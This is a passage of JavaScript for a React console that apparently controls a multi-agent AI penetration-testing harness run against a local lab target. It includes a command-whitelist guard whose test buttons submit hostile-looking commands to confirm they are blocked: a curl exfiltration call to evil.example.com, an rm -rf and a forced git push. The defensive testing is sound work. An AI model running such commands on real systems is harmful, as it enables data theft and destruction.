window.__ModuleLoader__.load({
  id: "@aegis/dsh-plugin-console",
  factory: (require) => {
    var module = { exports: {} };
    var exports = module.exports;
    Object.defineProperty(exports, Symbol.toStringTag, { value: "Module" });

    const React = require("react");
    const ReactDOM = require("react-dom");
    const { useState, useEffect, useCallback } = React;
    const h = React.createElement;

    const STYLE_ID = "aegis-dsh-console-styles";
    const CSS_TEXT = `
      .aegis-hdr-btn {
        display: inline-flex;
        align-items: center;
        gap: 6px;
        height: 28px;
        padding: 0 10px;
        border-radius: 6px;
        border: 1px solid rgba(16, 185, 129, 0.45);
        background: rgba(16, 185, 129, 0.12);
        color: #10b981;
        font-size: 12px;
        font-weight: 600;
        cursor: pointer;
        transition: all 0.15s ease;
      }
      .aegis-hdr-btn:hover {
        background: rgba(16, 185, 129, 0.22);
        border-color: #10b981;
      }
      .aegis-fab {
        position: fixed;
        right: 20px;
        bottom: 20px;
        z-index: 9990;
        display: inline-flex;
        align-items: center;
        gap: 8px;
        padding: 9px 15px;
        border-radius: 999px;
        border: 1px solid rgba(16, 185, 129, 0.55);
        background: #0f172a;
        color: #ecfdf5;
        font-size: 13px;
        font-weight: 600;
        box-shadow: 0 8px 24px rgba(0, 0, 0, 0.35);
        cursor: pointer;
        transition: transform 0.15s ease, box-shadow 0.15s ease;
      }
      .aegis-fab:hover {
        transform: translateY(-1px);
        box-shadow: 0 10px 28px rgba(16, 185, 129, 0.28);
        border-color: #34d399;
      }
      .aegis-backdrop {
        position: fixed;
        inset: 0;
        z-index: 9995;
        background: rgba(2, 6, 23, 0.68);
        backdrop-filter: blur(3px);
        display: flex;
        align-items: center;
        justify-content: center;
        padding: 20px;
      }
      .aegis-modal {
        width: min(1240px, 96vw);
        height: min(840px, 92vh);
        background: #0f172a;
        color: #e2e8f0;
        border: 1px solid #334155;
        border-radius: 14px;
        box-shadow: 0 24px 60px rgba(0, 0, 0, 0.65);
        display: flex;
        flex-direction: column;
        overflow: hidden;
        font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      }
      .aegis-topbar {
        padding: 12px 18px;
        background: #1e293b;
        border-bottom: 1px solid #334155;
        display: flex;
        align-items: center;
        justify-content: space-between;
        gap: 12px;
        flex-wrap: wrap;
      }
      .aegis-title {
        display: flex;
        align-items: center;
        gap: 10px;
        font-size: 15px;
        font-weight: 700;
        color: #f8fafc;
      }
      .aegis-badge {
        display: inline-flex;
        align-items: center;
        padding: 2px 8px;
        border-radius: 999px;
        font-size: 11px;
        font-weight: 600;
      }
      .aegis-badge-green { background: rgba(16, 185, 129, 0.18); color: #34d399; border: 1px solid rgba(16, 185, 129, 0.35); }
      .aegis-badge-blue { background: rgba(59, 130, 246, 0.18); color: #60a5fa; border: 1px solid rgba(59, 130, 246, 0.35); }
      .aegis-badge-amber { background: rgba(245, 158, 11, 0.18); color: #fbbf24; border: 1px solid rgba(245, 158, 11, 0.35); }
      .aegis-badge-red { background: rgba(239, 68, 68, 0.18); color: #f87171; border: 1px solid rgba(239, 68, 68, 0.35); }
      .aegis-badge-slate { background: rgba(148, 163, 184, 0.15); color: #cbd5e1; border: 1px solid rgba(148, 163, 184, 0.25); }
      .aegis-tabs {
        display: flex;
        align-items: center;
        gap: 6px;
        padding: 8px 18px;
        background: #0b1120;
        border-bottom: 1px solid #1e293b;
        flex-wrap: wrap;
      }
      .aegis-tab {
        padding: 7px 14px;
        border-radius: 8px;
        border: 1px solid transparent;
        background: transparent;
        color: #94a3b8;
        font-size: 13px;
        font-weight: 600;
        cursor: pointer;
      }
      .aegis-tab:hover { color: #f1f5f9; background: rgba(255,255,255,0.04); }
      .aegis-tab-active {
        background: rgba(16, 185, 129, 0.15);
        color: #34d399;
        border-color: rgba(16, 185, 129, 0.4);
      }
      .aegis-toolbar {
        padding: 10px 18px;
        background: #111827;
        border-bottom: 1px solid #1e293b;
        display: flex;
        align-items: center;
        gap: 8px;
        flex-wrap: wrap;
      }
      .aegis-btn {
        padding: 6px 12px;
        border-radius: 7px;
        border: 1px solid #334155;
        background: #1e293b;
        color: #e2e8f0;
        font-size: 12px;
        font-weight: 600;
        cursor: pointer;
        transition: all 0.12s;
      }
      .aegis-btn:hover:not(:disabled) { background: #334155; border-color: #475569; }
      .aegis-btn:disabled { opacity: 0.5; cursor: not-allowed; }
      .aegis-btn-primary {
        background: #059669;
        border-color: #10b981;
        color: #ffffff;
      }
      .aegis-btn-primary:hover:not(:disabled) { background: #10b981; }
      .aegis-btn-warn {
        background: rgba(245, 158, 11, 0.14);
        border-color: rgba(245, 158, 11, 0.4);
        color: #fbbf24;
      }
      .aegis-btn-warn:hover:not(:disabled) { background: rgba(245, 158, 11, 0.25); }
      .aegis-btn-danger {
        background: rgba(239, 68, 68, 0.14);
        border-color: rgba(239, 68, 68, 0.4);
        color: #f87171;
      }
      .aegis-btn-danger:hover:not(:disabled) { background: rgba(239, 68, 68, 0.25); }
      .aegis-content {
        flex: 1;
        min-height: 0;
        overflow-y: auto;
        padding: 16px 18px;
      }
      .aegis-steps-grid {
        display: grid;
        grid-template-columns: repeat(auto-fit, minmax(180px, 1fr));
        gap: 10px;
        margin-bottom: 16px;
      }
      .aegis-step-card {
        padding: 10px 12px;
        border-radius: 9px;
        border: 1px solid #1e293b;
        background: #111827;
      }
      .aegis-step-card.done { border-color: rgba(16, 185, 129, 0.4); background: rgba(16, 185, 129, 0.06); }
      .aegis-step-card.running { border-color: rgba(59, 130, 246, 0.5); background: rgba(59, 130, 246, 0.08); }
      .aegis-table {
        width: 100%;
        border-collapse: collapse;
        font-size: 12.5px;
      }
      .aegis-table th, .aegis-table td {
        padding: 9px 10px;
        text-align: left;
        border-bottom: 1px solid #1e293b;
        vertical-align: top;
      }
      .aegis-table th {
        color: #94a3b8;
        font-weight: 600;
        background: #111827;
      }
      .aegis-split {
        display: grid;
        grid-template-columns: 420px 1fr;
        gap: 14px;
        height: 100%;
        min-height: 460px;
      }
      @media (max-width: 900px) {
        .aegis-split { grid-template-columns: 1fr; }
      }
      .aegis-pre {
        margin: 0;
        padding: 12px;
        border-radius: 8px;
        background: #020617;
        border: 1px solid #1e293b;
        color: #cbd5e1;
        font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
        font-size: 12px;
        line-height: 1.55;
        white-space: pre-wrap;
        word-break: break-all;
        overflow-y: auto;
        max-height: 520px;
      }
      .aegis-input {
        padding: 6px 10px;
        border-radius: 6px;
        border: 1px solid #334155;
        background: #020617;
        color: #f8fafc;
        font-size: 12px;
      }
      .aegis-toast {
        margin: 0 18px;
        padding: 8px 12px;
        border-radius: 7px;
        background: rgba(16, 185, 129, 0.14);
        border: 1px solid rgba(16, 185, 129, 0.4);
        color: #6ee7b7;
        font-size: 12px;
      }
    `;

    function ensureStyles() {
      if (typeof document === "undefined") return;
      if (!document.getElementById(STYLE_ID)) {
        const tag = document.createElement("style");
        tag.id = STYLE_ID;
        tag.textContent = CSS_TEXT;
        document.head.appendChild(tag);
      }
    }

    async function apiGet(path) {
      const r = await fetch(`/aegis-api${path}`, { cache: "no-store" });
      return r.json();
    }

    async function apiPost(action, payload = {}) {
      const r = await fetch("/aegis-api/action", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ action, ...payload }),
      });
      return r.json();
    }

    function AegisConsoleModal({ open, onClose }) {
      const [tab, setTab] = useState("board");
      const [data, setData] = useState(null);
      const [toast, setToast] = useState("");
      const [selectedEvId, setSelectedEvId] = useState("E1");
      const [evDetail, setEvDetail] = useState(null);
      const [reportText, setReportText] = useState("");
      const [newCmdInput, setNewCmdInput] = useState("");
      const [testCmdInput, setTestCmdInput] = useState("curl -i http://127.0.0.1:18080/api/orders/2001");
      const [bbFilter, setBbFilter] = useState("ALL");

      const refresh = useCallback(async () => {
        try {
          const res = await apiGet("/state");
          if (res.ok) {
            setData(res);
            const targetUrl = res.state?.scope?.targetUrl;
            if (targetUrl && testCmdInput.includes("127.0.0.1:18080")) {
              setTestCmdInput(`curl -i ${targetUrl}/api/orders/2001`);
            }
          }
        } catch {}
      }, [testCmdInput]);

      useEffect(() => {
        if (!open) return;
        refresh();
        const timer = setInterval(refresh, 1200);
        return () => clearInterval(timer);
      }, [open, refresh]);

      const loadEvidence = useCallback(async (id) => {
        setSelectedEvId(id);
        try {
          const res = await apiGet(`/evidence?id=${encodeURIComponent(id)}`);
          if (res.ok) setEvDetail(res);
          else setEvDetail({ id, content: res.message || "未找到该证据原件" });
        } catch (e) {
          setEvDetail({ id, content: e.message });
        }
      }, []);

      const loadReport = useCallback(async () => {
        try {
          const res = await apiGet("/evidence?id=REPORT");
          if (res.ok) setReportText(res.content || "");
        } catch {}
      }, []);

      useEffect(() => {
        if (open && tab === "blackboard" && selectedEvId) {
          loadEvidence(selectedEvId);
        }
        if (open && tab === "report") {
          loadReport();
        }
      }, [open, tab, selectedEvId, loadEvidence, loadReport]);

      if (!open) return null;

      const state = data?.state || {};
      const steps = state.steps || [];
      const tasks = state.tasks || [];
      const bb = state.blackboard || { evidence: [], observations: [], hypotheses: [], findings: [], reviews: [] };
      const policy = data?.accessPolicy || { enabled: true, blockShellChaining: true, allowedCommands: [] };
      const auditLog = data?.accessAuditLog || [];
      const metrics = state.metrics || { modelCalls: 0, costUsd: 0 };
      const targetUrl = state.scope?.targetUrl || "http://127.0.0.1:18080";

      const notify = (msg) => {
        setToast(msg);
        setTimeout(() => setToast(""), 5000);
      };

      const handleStartWorkflow = async () => {
        const res = await apiPost("start_workflow");
        notify(res.message || "已启动演练");
        refresh();
      };

      const handleFault = async (faultType) => {
        const res = await apiPost("inject_fault", { faultType });
        notify(res.message || "已注入故障");
        refresh();
      };

      const handleSteer = async (taskId) => {
        const res = await apiPost("steer_task", { taskId, note: "网页端人工介入解除卡死并恢复" });
        notify(res.message);
        refresh();
      };

      const handleBuildReport = async () => {
        const res = await apiPost("build_report");
        if (res.ok) {
          setReportText(res.content || "");
          setTab("report");
          notify("终审安全评估报告已生成！");
        }
      };

      const handleTestCommand = async (cmd) => {
        const res = await apiPost("test_access_control", { command: cmd });
        if (res.ok) {
          const v = res.verdict;
          notify(`${v.allowed ? "✅ 放行" : "🚫 拦截"} [${v.rule}]: ${v.reason}`);
          refresh();
        }
      };

      const handleUpdateCommandRule = async (cmd, rulePatch) => {
        const currentRule = (policy.commandRules && policy.commandRules[cmd]) || {
          allowed: true,
          argWhitelistEnabled: false,
          allowedArgs: [],
        };
        const updatedRule = { ...currentRule, ...rulePatch };
        await apiPost("update_access_policy", {
          policy: {
            commandRules: {
              [cmd]: updatedRule,
            },
          },
        });
        notify(
          `已更新工具 [${cmd}] 策略: ${updatedRule.allowed ? "允许执行" : "禁止执行"} | 参数白名单: ${
            updatedRule.argWhitelistEnabled ? `开启 (${(updatedRule.allowedArgs || []).join(", ") || "空"})` : "关闭（不检查参数）"
          }`
        );
        refresh();
      };

      const handleRemoveCommand = async (cmd) => {
        await handleUpdateCommandRule(cmd, { allowed: false });
      };

      const handleAddCommand = async () => {
        const cmd = newCmdInput.trim();
        if (!cmd) return;
        await handleUpdateCommandRule(cmd, {
          allowed: true,
          argWhitelistEnabled: false,
          allowedArgs: [],
        });
        setNewCmdInput("");
      };

      const handleTogglePolicy = async (field) => {
        await apiPost("update_access_policy", { policy: { [field]: !policy[field] } });
        refresh();
      };

      // 组装黑板条目
      const allBbRows = [
        ...(bb.evidence || []).map((r) => ({ ...r, category: "E", label: "证据原件" })),
        ...(bb.observations || []).map((r) => ({ ...r, category: "O", label: "观测记录", summary: r.text || r.summary })),
        ...(bb.hypotheses || []).map((r) => ({ ...r, category: "H", label: "待验假设", summary: r.text || r.claim })),
        ...(bb.findings || []).map((r) => ({ ...r, category: "F", label: "已核验发现", summary: `[${r.severity}] ${r.title}: ${r.text || ""}` })),
        ...(bb.reviews || []).map((r) => ({ ...r, category: "R", label: r.verdict === "REJECT" ? "门禁拦截" : "门禁审查", summary: `[${r.stage} · ${r.verdict}] ${r.reason}` })),
      ].filter((r) => bbFilter === "ALL" || r.category === bbFilter);

      return h(
        "div",
        { className: "aegis-backdrop", onClick: (e) => e.target === e.currentTarget && onClose() },
        h(
          "div",
          { className: "aegis-modal" },
          // Top Header
          h(
            "div",
            { className: "aegis-topbar" },
            h(
              "div",
              { className: "aegis-title" },
              h("span", null, "🛡️ Aegis 安全协同控制台 (DeepSeek Harness 插件化 GUI)"),
              h(
                "span",
                { className: `aegis-badge ${state.status === "RUNNING" ? "aegis-badge-blue" : state.status === "COMPLETED" ? "aegis-badge-green" : "aegis-badge-slate"}` },
                state.status || "IDLE"
              ),
              h("span", { className: "aegis-badge aegis-badge-slate" }, `运行号: ${state.runId || "-"}`),
              h("span", { className: "aegis-badge aegis-badge-green" }, `API调用: ${metrics.modelCalls || 0}次 ($${(metrics.costUsd || 0).toFixed(4)})`),
              h("span", { className: "aegis-badge aegis-badge-amber" }, `授权靶场: ${targetUrl}`)
            ),
            h(
              "div",
              { style: { display: "flex", alignItems: "center", gap: "8px" } },
              h(
                "select",
                {
                  className: "aegis-input",
                  value: state.runId || "",
                  onChange: async (e) => {
                    await apiPost("switch_run", { runId: e.target.value });
                    refresh();
                  },
                },
                (data?.recentRuns || []).map((r) => h("option", { key: r, value: r }, `历史记录: ${r}`))
              ),
              h(
                "button",
                {
                  className: "aegis-btn",
                  onClick: async () => {
                    const res = await apiPost("new_run");
                    notify(res.message);
                    refresh();
                  },
                },
                "+ 新建实例"
              ),
              h("button", { className: "aegis-btn aegis-btn-danger", onClick: onClose }, "× 关闭 (Esc)")
            )
          ),

          // Navigation Tabs
          h(
            "div",
            { className: "aegis-tabs" },
            h(
              "button",
              { className: `aegis-tab ${tab === "board" ? "aegis-tab-active" : ""}`, onClick: () => setTab("board") },
              `📊 1. 阶段与协同任务板 (${tasks.filter((t) => t.status === "VERIFIED").length}/${tasks.length})`
            ),
            h(
              "button",
              { className: `aegis-tab ${tab === "acl" ? "aegis-tab-active" : ""}`, onClick: () => setTab("acl") },
              `🛡️ 2. 命令白名单访问控制插件 (${auditLog.length})`
            ),
            h(
              "button",
              { className: `aegis-tab ${tab === "blackboard" ? "aegis-tab-active" : ""}`, onClick: () => setTab("blackboard") },
              `🗂️ 3. 证据黑板与原件检视 (E:${bb.evidence?.length || 0} F:${bb.findings?.length || 0} R:${bb.reviews?.length || 0})`
            ),
            h(
              "button",
              { className: `aegis-tab ${tab === "report" ? "aegis-tab-active" : ""}`, onClick: () => setTab("report") },
              "📑 4. 终审安全评估报告"
            )
          ),

          // Action Toolbar
          h(
            "div",
            { className: "aegis-toolbar" },
            h(
              "button",
              {
                className: "aegis-btn aegis-btn-primary",
                disabled: data?.workflowRunning,
                onClick: handleStartWorkflow,
              },
              data?.workflowRunning ? "⏳ 正在运行多智能体安全取证..." : "▶ 一键启动靶场实战演练 (真实 DeepSeek API)"
            ),
            h(
              "button",
              { className: "aegis-btn aegis-btn-warn", onClick: () => handleFault("fake-complete") },
              "⚡ 故障注入: 无证据假完成"
            ),
            h(
              "button",
              { className: "aegis-btn aegis-btn-warn", onClick: () => handleFault("bad-ref") },
              "⚡ 故障注入: 伪造 E-NONEXISTENT"
            ),
            h(
              "button",
              { className: "aegis-btn aegis-btn-warn", onClick: () => handleFault("forbidden-cmd") },
              "⚡ 故障注入: 越界危险命令"
            ),
            h(
              "button",
              { className: "aegis-btn aegis-btn-warn", onClick: () => handleFault("stall") },
              "⚡ 故障注入: 工具超时卡死"
            ),
            h(
              "button",
              { className: "aegis-btn", onClick: handleBuildReport },
              "📑 生成/刷新评估报告"
            )
          ),

          toast ? h("div", { className: "aegis-toast", style: { marginTop: "8px" } }, toast) : null,

          // Main Content Area
          h(
            "div",
            { className: "aegis-content" },

            // TAB 1: STEPS & TASK BOARD
            tab === "board" &&
              h(
                "div",
                null,
                h("div", { style: { fontSize: "13px", fontWeight: 700, marginBottom: "8px", color: "#94a3b8" } }, "执行步骤区 (6-Stage Pipeline)"),
                h(
                  "div",
                  { className: "aegis-steps-grid" },
                  steps.map((st) =>
                    h(
                      "div",
                      {
                        key: st.id,
                        className: `aegis-step-card ${st.status === "DONE" ? "done" : st.status === "RUNNING" ? "running" : ""}`,
                      },
                      h(
                        "div",
                        { style: { display: "flex", justifyContent: "space-between", fontWeight: 700, fontSize: "12.5px", marginBottom: "4px" } },
                        h("span", null, st.title || st.id),
                        h(
                          "span",
                          {
                            style: {
                              color: st.status === "DONE" ? "#34d399" : st.status === "RUNNING" ? "#60a5fa" : "#64748b",
                            },
                          },
                          st.status === "DONE" ? "✓ 已完成" : st.status === "RUNNING" ? "● 进行中" : "○ 待执行"
                        )
                      ),
                      h(
                        "div",
                        { style: { fontSize: "11.5px", color: "#94a3b8", lineHeight: 1.4 } },
                        (st.items && st.items.length > 0 ? st.items[st.items.length - 1].text : null) || "等待前序步骤..."
                      )
                    )
                  )
                ),

                h(
                  "div",
                  { style: { fontSize: "13px", fontWeight: 700, marginBottom: "8px", color: "#94a3b8" } },
                  "协同任务板 (Task Board — 准入/准出双门禁与三态监控)"
                ),
                tasks.length === 0
                  ? h(
                      "div",
                      { style: { padding: "24px", textAlign: "center", color: "#64748b", border: "1px dashed #334155", borderRadius: "8px" } },
                      "暂无拆解任务 — 点击上方「▶ 一键启动靶场实战演练」即可驱动 DeepSeek Harness 生成 T1..T4 并自动取证核验"
                    )
                  : h(
                      "table",
                      { className: "aegis-table" },
                      h(
                        "thead",
                        null,
                        h(
                          "tr",
                          null,
                          h("th", null, "编号"),
                          h("th", null, "任务名称"),
                          h("th", null, "负责角色"),
                          h("th", null, "依赖锁"),
                          h("th", null, "三态监控状态"),
                          h("th", null, "准入 / 准出双门禁"),
                          h("th", null, "进展与结论摘要"),
                          h("th", null, "人工介入")
                        )
                      ),
                      h(
                        "tbody",
                        null,
                        tasks.map((t) =>
                          h(
                            "tr",
                            { key: t.id },
                            h("td", { style: { fontWeight: 700, color: "#38bdf8" } }, t.id),
                            h(
                              "td",
                              null,
                              h("div", { style: { fontWeight: 600 } }, t.title),
                              t.activeTool ? h("div", { style: { fontSize: "11px", color: "#60a5fa" } }, `工具: ${t.activeTool}`) : null
                            ),
                            h("td", null, h("span", { className: "aegis-badge aegis-badge-slate" }, t.role)),
                            h("td", null, (t.dependsOn || []).length ? t.dependsOn.join(", ") : "无依赖"),
                            h(
                              "td",
                              null,
                              h(
                                "span",
                                {
                                  className: `aegis-badge ${
                                    t.status === "VERIFIED"
                                      ? "aegis-badge-green"
                                      : t.status === "POSSIBLE_STALL" || t.status === "REJECTED"
                                      ? "aegis-badge-red"
                                      : t.status === "TOOL_RUNNING"
                                      ? "aegis-badge-blue"
                                      : "aegis-badge-amber"
                                  }`,
                                },
                                t.status
                              )
                            ),
                            h(
                              "td",
                              null,
                              h(
                                "div",
                                { style: { display: "flex", gap: "4px", flexWrap: "wrap" } },
                                h(
                                  "span",
                                  { className: `aegis-badge ${t.admission === "PASSED" ? "aegis-badge-green" : t.admission === "REJECTED" ? "aegis-badge-red" : "aegis-badge-slate"}` },
                                  `准入:${t.admission === "PASSED" ? "✓通过" : t.admission === "REJECTED" ? "✗拒绝" : "○待审"}`
                                ),
                                h(
                                  "span",
                                  {
                                    className: `aegis-badge ${
                                      t.acceptance === "PASSED" ? "aegis-badge-green" : t.acceptance === "REJECTED" ? "aegis-badge-red" : "aegis-badge-slate"
                                    }`,
                                  },
                                  `准出:${t.acceptance === "PASSED" ? `✓(${(t.outputEvidenceIds || []).join(",")})` : t.acceptance === "REJECTED" ? "✗打回" : "○待验"}`
                                )
                              )
                            ),
                            h("td", { style: { maxWidth: "280px", color: "#cbd5e1" } }, t.progress || "-"),
                            h(
                              "td",
                              null,
                              h(
                                "button",
                                { className: "aegis-btn", onClick: () => handleSteer(t.id) },
                                "↺ 恢复/改派"
                              )
                            )
                          )
                        )
                      )
                    )
              ),

            // TAB 2: ACCESS CONTROL PLUGIN
            tab === "acl" &&
              h(
                "div",
                null,
                h(
                  "div",
                  {
                    style: {
                      padding: "14px",
                      borderRadius: "10px",
                      border: "1px solid #334155",
                      background: "#111827",
                      marginBottom: "14px",
                    },
                  },
                  h(
                    "div",
                    { style: { display: "flex", justifyContent: "space-between", alignItems: "center", flexWrap: "wrap", gap: "10px", marginBottom: "12px" } },
                    h(
                      "div",
                      null,
                      h("div", { style: { fontWeight: 700, fontSize: "14px", color: "#34d399" } }, "插件模块：@aegis/dsh-plugin-access-control (plugins/aegis-access-control/index.mjs)"),
                      h(
                        "div",
                        { style: { fontSize: "12px", color: "#94a3b8", marginTop: "2px" } },
                        "通过 DeepSeek Harness 的 ctx.tools.guard(...) 挂载命令与参数白名单，无需修改任何主程序代码即可实时拦截越权命令。"
                      )
                    ),
                    h(
                      "div",
                      { style: { display: "flex", gap: "8px" } },
                      h(
                        "button",
                        {
                          className: `aegis-btn ${policy.enabled ? "aegis-btn-primary" : "aegis-btn-danger"}`,
                          onClick: () => handleTogglePolicy("enabled"),
                        },
                        policy.enabled ? "✓ 白名单门禁已开启" : "✗ 白名单门禁已关闭"
                      ),
                      h(
                        "button",
                        {
                          className: `aegis-btn ${policy.blockShellChaining ? "aegis-btn-primary" : ""}`,
                          onClick: () => handleTogglePolicy("blockShellChaining"),
                        },
                        policy.blockShellChaining ? "✓ 禁止命令拼接 (; | & >)" : "允许命令拼接"
                      )
                    )
                  ),

                  // Per-Command Rules Table (Command Switch + Per-Command Argument Whitelist Switch + Allowed Args)
                  h(
                    "div",
                    { style: { display: "flex", justifyContent: "space-between", alignItems: "center", marginBottom: "8px" } },
                    h(
                      "div",
                      { style: { fontSize: "12px", fontWeight: 600, color: "#cbd5e1" } },
                      "按工具/命令独立配置（可单独开启『参数白名单』以限制该命令访问的对象地址或路径；不开启则不检查该命令后面的参数）："
                    ),
                    h(
                      "div",
                      { style: { display: "flex", gap: "6px" } },
                      h("input", {
                        className: "aegis-input",
                        placeholder: "新增工具/命令名 (如 ssh, nmap)...",
                        value: newCmdInput,
                        onChange: (e) => setNewCmdInput(e.target.value),
                        onKeyDown: (e) => e.key === "Enter" && handleAddCommand(),
                        style: { width: "200px" },
                      }),
                      h("button", { className: "aegis-btn", onClick: handleAddCommand }, "+ 新增工具规则")
                    )
                  ),
                  h(
                    "table",
                    { className: "aegis-table", style: { marginBottom: "14px" } },
                    h(
                      "thead",
                      null,
                      h(
                        "tr",
                        null,
                        h("th", { style: { width: "110px" } }, "工具 / 命令"),
                        h("th", { style: { width: "120px" } }, "1. 命令是否允许"),
                        h("th", { style: { width: "170px" } }, "2. 参数白名单检查"),
                        h("th", null, "3. 允许的参数 / 目标对象地址白名单（逗号分隔，仅开启时生效）")
                      )
                    ),
                    h(
                      "tbody",
                      null,
                      Object.entries(policy.commandRules || {}).map(([cmd, rule]) =>
                        h(
                          "tr",
                          { key: cmd, style: { opacity: rule.allowed ? 1 : 0.55 } },
                          h(
                            "td",
                            { style: { fontFamily: "monospace", fontWeight: 700, color: "#38bdf8" } },
                            cmd
                          ),
                          h(
                            "td",
                            null,
                            h(
                              "button",
                              {
                                className: `aegis-btn ${rule.allowed ? "aegis-btn-primary" : "aegis-btn-danger"}`,
                                style: { padding: "3px 8px", fontSize: "11px" },
                                onClick: () => handleUpdateCommandRule(cmd, { allowed: !rule.allowed }),
                              },
                              rule.allowed ? "✓ 允许执行" : "✗ 禁止执行"
                            )
                          ),
                          h(
                            "td",
                            null,
                            h(
                              "button",
                              {
                                className: `aegis-btn ${rule.argWhitelistEnabled ? "aegis-btn-warn" : ""}`,
                                style: { padding: "3px 8px", fontSize: "11px" },
                                onClick: () =>
                                  handleUpdateCommandRule(cmd, {
                                    argWhitelistEnabled: !rule.argWhitelistEnabled,
                                  }),
                              },
                              rule.argWhitelistEnabled ? "🔒 已开启参数白名单" : "🔓 未开启 (不检查参数)"
                            )
                          ),
                          h(
                            "td",
                            null,
                            rule.argWhitelistEnabled
                              ? h("input", {
                                  className: "aegis-input",
                                  style: { width: "100%", fontFamily: "monospace", fontSize: "11px" },
                                  defaultValue: (rule.allowedArgs || []).join(", "),
                                  placeholder: "输入允许的目标地址、路径前缀或子命令（逗号分隔，如 http://127.0.0.1, http://localhost）",
                                  onBlur: (e) => {
                                    const nextArgs = e.target.value
                                      .split(",")
                                      .map((s) => s.trim())
                                      .filter(Boolean);
                                    if (nextArgs.join(",") !== (rule.allowedArgs || []).join(",")) {
                                      handleUpdateCommandRule(cmd, { allowedArgs: nextArgs });
                                    }
                                  },
                                  onKeyDown: (e) => {
                                    if (e.key === "Enter") e.target.blur();
                                  },
                                })
                              : h(
                                  "span",
                                  { style: { color: "#64748b", fontSize: "11px" } },
                                  "未开启参数白名单 — 只要命令允许，不对后面的参数或对象地址做白名单限制"
                                )
                          )
                        )
                      )
                    )
                  ),

                  // One-click Guard Test Bar
                  h("div", { style: { fontSize: "12px", fontWeight: 600, color: "#cbd5e1", marginBottom: "6px" } }, "一键实测『命令开关 + 按工具参数白名单』放行与拦截："),
                  h(
                    "div",
                    { style: { display: "flex", gap: "8px", flexWrap: "wrap", marginBottom: "10px" } },
                    h(
                      "button",
                      {
                        className: "aegis-btn aegis-btn-primary",
                        onClick: () => handleTestCommand(`curl -i ${targetUrl}/api/orders/2001`),
                      },
                      "✅ 测试放行: curl 命中参数白名单地址"
                    ),
                    h(
                      "button",
                      {
                        className: "aegis-btn aegis-btn-danger",
                        onClick: () => handleTestCommand("curl -i https://evil.example.com/exfil"),
                      },
                      "🚫 测试拦截: curl 目标地址不在参数白名单"
                    ),
                    h(
                      "button",
                      {
                        className: "aegis-btn aegis-btn-primary",
                        onClick: () => handleTestCommand("git status"),
                      },
                      "✅ 测试放行: git status (命中 git 参数白名单)"
                    ),
                    h(
                      "button",
                      {
                        className: "aegis-btn aegis-btn-danger",
                        onClick: () => handleTestCommand("git push --force origin main"),
                      },
                      "🚫 测试拦截: git push (不在 git 参数白名单)"
                    ),
                    h(
                      "button",
                      {
                        className: "aegis-btn aegis-btn-primary",
                        onClick: () => handleTestCommand("ls -la /tmp /var"),
                      },
                      "✅ 测试放行: ls 任意参数 (未开启参数白名单)"
                    ),
                    h(
                      "button",
                      {
                        className: "aegis-btn aegis-btn-danger",
                        onClick: () => handleTestCommand("rm -rf /tmp/aegis-lab"),
                      },
                      "🚫 测试拦截: rm -rf (非白名单命令)"
                    )
                  ),
                  h(
                    "div",
                    { style: { display: "flex", gap: "8px" } },
                    h("input", {
                      className: "aegis-input",
                      style: { flex: 1 },
                      value: testCmdInput,
                      onChange: (e) => setTestCmdInput(e.target.value),
                      placeholder: "输入任意命令与参数测试访问控制插件...",
                    }),
                    h(
                      "button",
                      { className: "aegis-btn aegis-btn-primary", onClick: () => handleTestCommand(testCmdInput) },
                      "⚡ 执行白名单校验"
                    )
                  )
                ),

                h("div", { style: { fontSize: "13px", fontWeight: 700, marginBottom: "8px", color: "#94a3b8" } }, "访问控制实时审计记录 (Access Control Guard Audit Log)"),
                auditLog.length === 0
                  ? h("div", { style: { color: "#64748b", padding: "16px" } }, "暂无审计记录，点击上方测试按钮或启动靶场演练即可查看实时放行/拦截日志。")
                  : h(
                      "table",
                      { className: "aegis-table" },
                      h(
                        "thead",
                        null,
                        h(
                          "tr",
                          null,
                          h("th", null, "审计编号"),
                          h("th", null, "时间"),
                          h("th", null, "调用角色 / 工具"),
                          h("th", null, "执行的命令与参数"),
                          h("th", null, "门禁裁决"),
                          h("th", null, "命中规则"),
                          h("th", null, "详细原因")
                        )
                      ),
                      h(
                        "tbody",
                        null,
                        auditLog.map((row) =>
                          h(
                            "tr",
                            { key: row.id },
                            h("td", { style: { fontWeight: 700 } }, row.id),
                            h("td", { style: { color: "#64748b", fontSize: "11px" } }, (row.time || "").slice(11, 19)),
                            h("td", null, `${row.role} / ${row.tool}`),
                            h("td", { style: { fontFamily: "monospace", color: "#e2e8f0" } }, row.command),
                            h(
                              "td",
                              null,
                              h(
                                "span",
                                { className: `aegis-badge ${row.decision === "ALLOW" ? "aegis-badge-green" : "aegis-badge-red"}` },
                                row.decision === "ALLOW" ? "✓ ALLOW (放行)" : "✗ DENY (拦截)"
                              )
                            ),
                            h("td", { style: { fontFamily: "monospace", fontSize: "11.5px" } }, row.rule),
                            h("td", { style: { color: row.decision === "ALLOW" ? "#94a3b8" : "#fca5a5" } }, row.reason)
                          )
                        )
                      )
                    )
              ),

            // TAB 3: EVIDENCE BLACKBOARD
            tab === "blackboard" &&
              h(
                "div",
                { className: "aegis-split" },
                h(
                  "div",
                  { style: { display: "flex", flexDirection: "column", gap: "8px", overflowY: "auto" } },
                  h(
                    "div",
                    { style: { display: "flex", gap: "4px", flexWrap: "wrap", marginBottom: "4px" } },
                    ["ALL", "E", "O", "H", "F", "R"].map((f) =>
                      h(
                        "button",
                        {
                          key: f,
                          className: `aegis-btn ${bbFilter === f ? "aegis-btn-primary" : ""}`,
                          style: { padding: "4px 9px", fontSize: "11px" },
                          onClick: () => setBbFilter(f),
                        },
                        f === "ALL" ? "全部" : `${f}#`
                      )
                    )
                  ),
                  allBbRows.length === 0
                    ? h("div", { style: { color: "#64748b", padding: "16px" } }, "黑板暂无记录")
                    : allBbRows.map((item) =>
                        h(
                          "div",
                          {
                            key: item.id,
                            onClick: () => item.category === "E" && loadEvidence(item.id),
                            style: {
                              padding: "10px 12px",
                              borderRadius: "8px",
                              border: `1px solid ${selectedEvId === item.id ? "#10b981" : "#1e293b"}`,
                              background: selectedEvId === item.id ? "rgba(16, 185, 129, 0.1)" : "#111827",
                              cursor: item.category === "E" ? "pointer" : "default",
                            },
                          },
                          h(
                            "div",
                            { style: { display: "flex", justifyContent: "space-between", alignItems: "center", marginBottom: "4px" } },
                            h(
                              "span",
                              {
                                className: `aegis-badge ${
